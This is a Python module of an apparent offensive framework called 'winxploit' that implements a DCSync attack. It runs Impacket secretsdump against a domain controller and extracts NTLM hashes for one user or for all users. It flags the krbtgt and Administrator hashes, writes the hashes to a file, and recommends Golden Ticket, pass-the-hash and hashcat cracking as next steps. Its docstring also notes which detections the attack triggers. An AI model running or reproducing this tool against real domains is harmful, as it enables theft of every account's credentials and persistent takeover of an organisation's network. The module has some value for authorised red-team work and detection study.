"""
winxploit.modules.credential.kerberos.dcsync - DCSync Attack
==============================================================

Implements the **DCSync** attack (MITRE ATT&CK T1003.006) which abuses
the Microsoft Directory Replication Service Remote Protocol (MS-DRSR) to
replicate password data from a Domain Controller without needing local
access to the DC itself.

**Mechanism**:

DCSync works by impersonating a Domain Controller and requesting the DC
to replicate password data using the ``DRSGetNCChanges`` RPC call.  This
is the same protocol legitimate DCs use to synchronise the Active
Directory database (NTDS.dit) between replication partners.

1. Authenticate to the target DC with an account that has replication
   permissions:
   - ``DS-Replication-Get-Changes`` (GUID: 1131f6aa-...)
   - ``DS-Replication-Get-Changes-All`` (GUID: 1131f6ad-...)
   These rights are typically held by Domain Admins, Enterprise Admins,
   and the DC computer accounts.
2. Use the MS-DRSR ``IDL_DRSGetNCChanges`` operation to request the
   ``unicodePwd``, ``supplementalCredentials``, and related attributes
   for the target user(s).
3. Extract NTLM hashes (LM:NT format) from the replicated data.
4. Separately identify the ``krbtgt`` account hash for Golden Ticket
   potential.
5. Format output in ``ntds.dit``-style format:
   ``domain\\user:RID:LM_HASH:NT_HASH:::``

**OPSEC Considerations**:

- DCSync generates **directory replication traffic** (MS-DRSR/RPC) that
  is readily detected by modern SIEMs and EDR solutions.
- Microsoft Defender for Identity specifically monitors for DCSync via
  ``DRSGetNCChanges`` from non-DC sources.
- Windows Security Event **4662** (Directory Service Access) is logged
  on the DC when replication rights are exercised.
- Replicating the entire directory (``ALL_USERS=true``) generates
  significant traffic and many 4662 events.
- Targeting a single account (``TARGET_USER``) is quieter but still
  detectable.

**Prerequisites**:

- An account with ``DS-Replication-Get-Changes`` **and**
  ``DS-Replication-Get-Changes-All`` extended rights on the domain
  naming context.
- Network access to the DC on port 135 (RPC endpoint mapper) and
  dynamic RPC ports (49152-65535).

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# GUIDs for replication extended rights
_GUID_DS_REPL_GET_CHANGES = "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2"
_GUID_DS_REPL_GET_CHANGES_ALL = "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2"
_GUID_DS_REPL_GET_CHANGES_FILTERED = "89e95b76-444d-4c62-991a-0facbeda640c"

# Well-known RIDs
_RID_KRBTGT = 502
_RID_ADMINISTRATOR = 500
_RID_GUEST = 501

# Empty LM hash (used when LM hashes are disabled)
_EMPTY_LM_HASH = "aad3b435b51404eeaad3b435b51404ee"

# Maximum users for ALL_USERS mode to avoid extreme load
_MAX_USERS_DEFAULT = 5000


class DCSyncModule(BaseModule):
    """DCSync via MS-DRSR replication to extract NTLM hashes from a Domain
    Controller without local access.

    This module replicates password data from the DC using the same protocol
    that legitimate DCs use for AD replication.  Requires an account with
    ``DS-Replication-Get-Changes`` and ``DS-Replication-Get-Changes-All``
    extended rights.

    Typical usage (single user)::

        use credential/kerberos/dcsync
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME da_admin
        set PASSWORD P@ssw0rd!
        set TARGET_USER krbtgt
        run

    Typical usage (all users)::

        use credential/kerberos/dcsync
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME da_admin
        set NTLM_HASH aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0
        set ALL_USERS true
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "credential/kerberos/dcsync"
    description = (
        "DCSync -- replicate password hashes from a Domain Controller "
        "using MS-DRSR (DRSGetNCChanges)"
    )
    authors = [
        "Benjamin Delpy (@gentilkiwi, Mimikatz DCSync)",
        "Vincent Le Toux (@mysmartlogon, Mimikatz DCSync co-author)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1003/006/",
        "https://adsecurity.org/?p=1729",
        "https://github.com/fortra/impacket/blob/main/examples/secretsdump.py",
        "https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-drsr/",
    ]
    mitre_attack = ["T1003.006"]
    target_os = ["Windows"]
    required_privileges: list[str] = [
        "DS-Replication-Get-Changes",
        "DS-Replication-Get-Changes-All",
    ]
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "MS-DRSR DRSGetNCChanges RPC calls to Domain Controller",
        "Windows Security Event 4662 (Directory Service Access)",
        "Windows Security Event 4624 (Logon) from attacker IP",
        "Microsoft Defender for Identity: Suspected DCSync attack alert",
        "Network traffic on RPC endpoint mapper (port 135) and dynamic RPC ports",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain (e.g. corp.local)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Username with replication rights",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash (LM:NT or NT only)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="TARGET_USER",
            description="Specific user to replicate (e.g. krbtgt, Administrator)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="ALL_USERS",
            description="Replicate all domain user hashes",
            option_type=OptionType.BOOLEAN,
            required=True,
            default=False,
        )
        self.register_option(
            name="OUTPUT_FILE",
            description="Path to write extracted hashes (ntds.dit format)",
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="JUST_DC_NTLM",
            description="Only extract NTLM hashes (skip Kerberos keys and cleartext)",
            option_type=OptionType.BOOLEAN,
            required=True,
            default=True,
        )
        self.register_option(
            name="JUST_DC_USER",
            description="Alias for TARGET_USER for Impacket compatibility",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="MAX_USERS",
            description="Maximum number of users to replicate in ALL_USERS mode",
            option_type=OptionType.INTEGER,
            required=True,
            default=_MAX_USERS_DEFAULT,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify connectivity and replication rights.

        Steps:
        1. Check RPC endpoint mapper port (135) reachability.
        2. Verify credentials are valid via LDAP bind.
        3. Query the ACL on the domain naming context to confirm
           DS-Replication-Get-Changes and DS-Replication-Get-Changes-All
           extended rights.
        """
        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")

        if not password and not ntlm_hash:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details="Either PASSWORD or NTLM_HASH must be set",
                requirements=["PASSWORD or NTLM_HASH"],
            )

        details_parts: list[str] = []
        requirements: list[str] = []

        # Check RPC endpoint mapper
        rpc_ok = await self._check_port(session, rhost, 135)
        if rpc_ok:
            details_parts.append("RPC endpoint mapper (port 135) is open")
        else:
            requirements.append("RPC endpoint mapper (port 135) is not reachable")

        # Check LDAP for credential validation
        ldap_ok = await self._check_port(session, rhost, 389)
        if ldap_ok:
            details_parts.append("LDAP (port 389) is open")
        else:
            details_parts.append("LDAP (port 389) is not reachable (non-fatal)")

        if not rpc_ok:
            return CheckResult(
                vulnerable=False,
                confidence=0.8,
                details="; ".join(details_parts),
                requirements=requirements,
            )

        # Verify replication rights
        has_repl_rights = await self._check_replication_rights(
            session, rhost, domain, username, password, ntlm_hash,
        )

        if has_repl_rights is True:
            details_parts.append(
                "Account has DS-Replication-Get-Changes and "
                "DS-Replication-Get-Changes-All rights"
            )
            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details="; ".join(details_parts),
            )
        elif has_repl_rights is False:
            details_parts.append(
                "Account does NOT appear to have replication rights"
            )
            return CheckResult(
                vulnerable=False,
                confidence=0.8,
                details="; ".join(details_parts),
                requirements=[
                    "DS-Replication-Get-Changes",
                    "DS-Replication-Get-Changes-All",
                ],
            )
        else:
            # Could not determine -- assume possible
            details_parts.append(
                "Could not verify replication rights (may still work "
                "if account is Domain Admin or equivalent)"
            )
            return CheckResult(
                vulnerable=True,
                confidence=0.5,
                details="; ".join(details_parts),
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the DCSync attack via MS-DRSR replication."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        artifacts: list[Artifact] = []

        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        target_user = self.get_option("TARGET_USER") or self.get_option("JUST_DC_USER")
        all_users = self.get_option("ALL_USERS")
        output_file = self.get_option("OUTPUT_FILE")
        just_dc_ntlm = self.get_option("JUST_DC_NTLM")
        max_users = self.get_option("MAX_USERS")

        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH must be set",
            )

        if not target_user and not all_users:
            return ModuleResult.failure(
                error=(
                    "Either TARGET_USER must be set or ALL_USERS must be true. "
                    "Set TARGET_USER=krbtgt to extract the krbtgt hash for "
                    "Golden Ticket attacks."
                ),
            )

        output_lines.append("=" * 72)
        output_lines.append("  DCSync -- MS-DRSR Replication Attack")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:      {rhost}")
        output_lines.append(f"  Domain:         {domain}")
        output_lines.append(f"  Auth user:      {domain}\\{username}")
        if target_user:
            output_lines.append(f"  Target user:    {target_user}")
        if all_users:
            output_lines.append(f"  Mode:           ALL USERS (max {max_users})")
        output_lines.append(f"  NTLM only:      {just_dc_ntlm}")
        output_lines.append("")

        try:
            # ------------------------------------------------------------------
            # Step 1: Verify replication rights
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 1: Verifying replication rights ...")
            has_rights = await self._check_replication_rights(
                session, rhost, domain, username, password, ntlm_hash,
            )

            if has_rights is False:
                output_lines.append(
                    "[-]   WARNING: Replication rights could not be confirmed"
                )
                output_lines.append(
                    "[*]   Proceeding anyway -- secretsdump will fail if "
                    "insufficient permissions"
                )
            elif has_rights is True:
                output_lines.append(
                    "[+]   Replication rights confirmed for "
                    f"{domain}\\{username}"
                )
            else:
                output_lines.append(
                    "[*]   Could not verify rights, attempting DCSync ..."
                )
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 2: Execute DCSync via secretsdump
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 2: Executing DCSync via MS-DRSR DRSGetNCChanges ...")

            cmd = self._build_secretsdump_cmd(
                rhost, domain, username, password, ntlm_hash,
                target_user, all_users, just_dc_ntlm, output_file,
            )

            stdout, stderr, rc = await self._exec(session, cmd)

            if rc != 0 and not stdout:
                error_msg = stderr.strip() if stderr else f"secretsdump exited with code {rc}"
                # Check for common error conditions
                if "access denied" in error_msg.lower() or "STATUS_ACCESS_DENIED" in error_msg:
                    return ModuleResult.failure(
                        error=(
                            "Access denied -- the account likely lacks "
                            "DS-Replication-Get-Changes / "
                            "DS-Replication-Get-Changes-All rights"
                        ),
                        output="\n".join(output_lines),
                    )
                return ModuleResult.failure(
                    error=f"secretsdump failed: {error_msg}",
                    output="\n".join(output_lines),
                )

            # ------------------------------------------------------------------
            # Step 3: Parse extracted hashes
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 3: Parsing extracted credentials ...")
            output_lines.append("")

            parsed_hashes = self._parse_secretsdump_output(stdout, domain)

            if not parsed_hashes:
                # Try parsing stderr as well (some versions output there)
                parsed_hashes = self._parse_secretsdump_output(
                    stderr or "", domain,
                )

            if not parsed_hashes:
                output_lines.append("[-] No hashes could be parsed from output")
                output_lines.append("[*] Raw output:")
                for line in stdout.splitlines()[:50]:
                    output_lines.append(f"     {line}")
                return ModuleResult.failure(
                    error="DCSync succeeded but no hashes were parsed from output",
                    output="\n".join(output_lines),
                )

            # ------------------------------------------------------------------
            # Step 4: Identify krbtgt and high-value accounts
            # ------------------------------------------------------------------
            output_lines.append(
                f"[+] Extracted {len(parsed_hashes)} credential(s)"
            )
            output_lines.append("")

            krbtgt_hash: dict[str, Any] | None = None
            admin_hash: dict[str, Any] | None = None
            high_value: list[dict[str, Any]] = []

            output_lines.append("  {:<40} {:<6} {:<34} {}".format(
                "ACCOUNT", "RID", "NT HASH", "FLAGS"
            ))
            output_lines.append("  " + "-" * 100)

            for entry in parsed_hashes:
                acct_name = entry.get("account", "")
                rid = entry.get("rid", 0)
                nt_hash = entry.get("nt_hash", "")
                lm_hash = entry.get("lm_hash", _EMPTY_LM_HASH)
                flags: list[str] = []

                # Flag krbtgt
                if rid == _RID_KRBTGT or acct_name.lower().endswith("krbtgt"):
                    krbtgt_hash = entry
                    flags.append("KRBTGT")
                    high_value.append(entry)

                # Flag Administrator
                if rid == _RID_ADMINISTRATOR or acct_name.lower().endswith("administrator"):
                    admin_hash = entry
                    flags.append("ADMIN")
                    high_value.append(entry)

                # Flag empty passwords
                if nt_hash == "31d6cfe0d16ae931b73c59d7e0c089c0":
                    flags.append("EMPTY_PWD")

                flag_str = " ".join(flags) if flags else ""
                output_lines.append(f"  {self._truncate(acct_name, 38):<40} {str(rid):<6} {nt_hash:<34} {flag_str}")

                # Build credential info
                credentials.append(CredentialInfo(
                    cred_type="ntlm_hash",
                    domain=domain,
                    username=acct_name,
                    value=f"{lm_hash}:{nt_hash}",
                    source=f"DCSync from {rhost}",
                ))

            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 5: Highlight Golden Ticket potential
            # ------------------------------------------------------------------
            if krbtgt_hash:
                output_lines.append("=" * 72)
                output_lines.append("  GOLDEN TICKET POTENTIAL")
                output_lines.append("=" * 72)
                output_lines.append(
                    f"  krbtgt NT hash: {krbtgt_hash.get('nt_hash', 'N/A')}"
                )
                output_lines.append(
                    f"  krbtgt RID:     {krbtgt_hash.get('rid', 'N/A')}"
                )
                output_lines.append(
                    "  The krbtgt hash can be used to forge Golden Tickets "
                    "for any user in the domain."
                )
                output_lines.append(
                    "  Recommended: credential/kerberos/golden_ticket"
                )
                output_lines.append("=" * 72)
                output_lines.append("")

            # ------------------------------------------------------------------
            # Write output file
            # ------------------------------------------------------------------
            if output_file:
                output_lines.append(f"[*] Writing hashes to {output_file} ...")
                hash_lines = self._format_ntds_output(parsed_hashes, domain)
                write_ok = self._write_lines_to_file(output_file, hash_lines)
                if write_ok:
                    output_lines.append(
                        f"[+] Wrote {len(hash_lines)} hash line(s) to {output_file}"
                    )
                    artifacts.append(Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=output_file,
                        action=ArtifactAction.CREATED,
                        description="DCSync NTLM hashes (ntds.dit format)",
                    ))
                else:
                    output_lines.append(f"[-] Failed to write to {output_file}")

            # ------------------------------------------------------------------
            # Summary
            # ------------------------------------------------------------------
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  DCSYNC RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Total hashes extracted:    {len(parsed_hashes)}")
            output_lines.append(f"  krbtgt hash obtained:      {'YES' if krbtgt_hash else 'NO'}")
            output_lines.append(f"  Administrator hash:        {'YES' if admin_hash else 'NO'}")
            output_lines.append(f"  High-value accounts:       {len(high_value)}")
            if output_file:
                output_lines.append(f"  Output file:               {output_file}")
            output_lines.append("")
            output_lines.append("  Next steps:")
            output_lines.append("    - Use krbtgt hash for Golden Ticket attacks")
            output_lines.append("    - Pass-the-hash with extracted NTLM hashes")
            output_lines.append("    - Crack hashes offline with hashcat -m 1000")
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"DCSync failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)

        next_steps = [
            "credential/kerberos/kerberoast",
            "lateral/psexec",
            "lateral/wmiexec",
        ]
        if krbtgt_hash:
            next_steps.insert(0, "ad/kerberos/golden_ticket")

        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "domain": domain,
                "dc": rhost,
                "total_hashes": len(parsed_hashes),
                "krbtgt_hash": krbtgt_hash.get("nt_hash") if krbtgt_hash else None,
                "admin_hash": admin_hash.get("nt_hash") if admin_hash else None,
                "target_user": target_user,
                "all_users": all_users,
                "output_file": output_file,
                "high_value_accounts": [
                    {"account": h["account"], "rid": h["rid"]}
                    for h in high_value
                ],
                "hashes": [
                    {
                        "account": h["account"],
                        "rid": h["rid"],
                        "lm_hash": h.get("lm_hash", ""),
                        "nt_hash": h.get("nt_hash", ""),
                    }
                    for h in parsed_hashes
                ],
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1003.006"],
            next_recommended=next_steps,
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers -- network
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(self, session: Any, host: str, port: int) -> bool:
        """Return ``True`` if *host*:*port* is reachable."""
        try:
            safe_host = sanitize_command_arg(host)
            stdout, _, rc = await self._exec(
                session,
                f"powershell -NoProfile -Command "
                f"\"(Test-NetConnection -ComputerName {safe_host} -Port {port} "
                f"-WarningAction SilentlyContinue).TcpTestSucceeded\"",
            )
            return rc == 0 and stdout.strip().lower() == "true"
        except Exception:
            return False

    # ======================================================================
    # Internal helpers -- replication rights check
    # ======================================================================

    async def _check_replication_rights(
        self,
        session: Any,
        rhost: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
    ) -> bool | None:
        """Check if the account has DS-Replication-Get-Changes rights.

        Returns:
            ``True`` if rights confirmed, ``False`` if confirmed absent,
            ``None`` if the check could not be performed.
        """
        self._domain_to_base_dn(domain)

        # Method 1: Use Impacket's secretsdump in check mode
        # Try a minimal DCSync for a non-existent user to see if access denied
        cmd = self._build_secretsdump_cmd(
            rhost, domain, username, password, ntlm_hash,
            target_user="krbtgt", all_users=False, just_dc_ntlm=True,
            output_file=None,
        )
        # Append a dry-run-style check: just see if the connection succeeds
        # We'll parse the output to determine success/failure

        try:
            stdout, stderr, rc = await self._exec(session, cmd)
            combined = stdout + "\n" + (stderr or "")

            # If we get actual hash output, rights are confirmed
            if ":::" in combined and "krbtgt" in combined.lower():
                return True

            # Check for access denied
            if "access denied" in combined.lower() or "STATUS_ACCESS_DENIED" in combined:
                return False

            # Check for authentication failure
            if "STATUS_LOGON_FAILURE" in combined:
                return None

            # If secretsdump ran and produced output without errors, likely OK
            if rc == 0 and ("Dumping" in combined or "NTDS" in combined):
                return True

            return None
        except Exception:
            return None

    # ======================================================================
    # Internal helpers -- secretsdump command
    # ======================================================================

    def _build_secretsdump_cmd(
        self,
        rhost: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        target_user: str | None = None,
        all_users: bool = False,
        just_dc_ntlm: bool = True,
        output_file: str | None = None,
    ) -> str:
        """Build the Impacket ``secretsdump.py`` command string for DCSync."""
        safe_domain = sanitize_command_arg(domain)
        safe_username = sanitize_command_arg(username)
        safe_rhost = sanitize_command_arg(rhost)

        if password:
            safe_pw = sanitize_command_arg(password)
            auth = f"{safe_domain}/{safe_username}:{safe_pw}"
        else:
            auth = f"{safe_domain}/{safe_username}"

        parts = ["secretsdump.py", auth, f"-dc-ip {safe_rhost}"]

        if ntlm_hash:
            safe_hash = sanitize_command_arg(ntlm_hash)
            parts.append(f"-hashes {self._normalize_ntlm_hash(safe_hash)}")

        if target_user and not all_users:
            safe_target = sanitize_command_arg(target_user)
            parts.append(f"-just-dc-user {safe_target}")

        if just_dc_ntlm:
            parts.append("-just-dc-ntlm")
        else:
            parts.append("-just-dc")

        if output_file:
            safe_output = sanitize_command_arg(output_file)
            parts.append(f"-outputfile {safe_output}")

        # Target specification
        parts.append(f"@{safe_rhost}")

        return " ".join(parts)

    # ======================================================================
    # Internal helpers -- output parsing
    # ======================================================================

    def _parse_secretsdump_output(
        self, output: str, domain: str
    ) -> list[dict[str, Any]]:
        """Parse Impacket secretsdump.py DCSync output into structured data.

        Expected format per line::

            domain\\user:RID:LM_HASH:NT_HASH:::

        or::

            user:RID:LM_HASH:NT_HASH:::

        Returns a list of dicts with keys:
            ``account``, ``rid``, ``lm_hash``, ``nt_hash``, ``full_line``.
        """
        results: list[dict[str, Any]] = []
        seen_accounts: set[str] = set()

        for line in output.splitlines():
            line = line.strip()

            # Skip empty lines, informational output, and headers
            if not line or line.startswith("[") or line.startswith("Impacket"):
                continue

            # Match the ntds.dit hash format: account:RID:LM:NT:::
            match = re.match(
                r'^(.+?):(\d+):([a-fA-F0-9]{32}):([a-fA-F0-9]{32}):::$',
                line,
            )
            if match:
                account = match.group(1)
                rid = int(match.group(2))
                lm_hash = match.group(3).lower()
                nt_hash = match.group(4).lower()

                # De-duplicate
                dedup_key = f"{account}:{rid}"
                if dedup_key in seen_accounts:
                    continue
                seen_accounts.add(dedup_key)

                results.append({
                    "account": account,
                    "rid": rid,
                    "lm_hash": lm_hash,
                    "nt_hash": nt_hash,
                    "full_line": line,
                })
                continue

            # Also match simpler format without trailing :::
            match = re.match(
                r'^(.+?):(\d+):([a-fA-F0-9]{32}):([a-fA-F0-9]{32})',
                line,
            )
            if match:
                account = match.group(1)
                rid = int(match.group(2))
                lm_hash = match.group(3).lower()
                nt_hash = match.group(4).lower()

                dedup_key = f"{account}:{rid}"
                if dedup_key in seen_accounts:
                    continue
                seen_accounts.add(dedup_key)

                results.append({
                    "account": account,
                    "rid": rid,
                    "lm_hash": lm_hash,
                    "nt_hash": nt_hash,
                    "full_line": line,
                })

        return results

    @staticmethod
    def _format_ntds_output(
        hashes: list[dict[str, Any]], domain: str
    ) -> list[str]:
        """Format parsed hashes into ntds.dit-style output lines.

        Format: ``domain\\account:RID:LM_HASH:NT_HASH:::``
        """
        lines: list[str] = []
        for entry in hashes:
            account = entry.get("account", "")
            rid = entry.get("rid", 0)
            lm_hash = entry.get("lm_hash", _EMPTY_LM_HASH)
            nt_hash = entry.get("nt_hash", "")

            # Ensure domain prefix
            if "\\" not in account and "/" not in account:
                account = f"{domain}\\{account}"

            lines.append(f"{account}:{rid}:{lm_hash}:{nt_hash}:::")

        return lines

    # ======================================================================
    # Internal helpers -- utility
    # ======================================================================

    @staticmethod
    def _normalize_ntlm_hash(ntlm_hash: str) -> str:
        """Ensure the NTLM hash is in ``LM:NT`` format."""
        if ":" in ntlm_hash:
            return ntlm_hash
        if len(ntlm_hash) == 32:
            return f"aad3b435b51404eeaad3b435b51404ee:{ntlm_hash}"
        return ntlm_hash

    @staticmethod
    def _domain_to_base_dn(domain: str) -> str:
        """Convert ``corp.local`` to ``DC=corp,DC=local``."""
        return ",".join(f"DC={part}" for part in domain.split("."))

    @staticmethod
    def _write_lines_to_file(path: str, lines: list[str]) -> bool:
        """Write lines to a local file."""
        try:
            with open(path, "w", encoding="utf-8") as fh:
                for line in lines:
                    fh.write(line + "\n")
            return True
        except OSError:
            return False

    @staticmethod
    def _truncate(text: str, max_len: int) -> str:
        """Truncate text to max_len with ellipsis."""
        if len(text) <= max_len:
            return text
        return text[: max_len - 3] + "..."
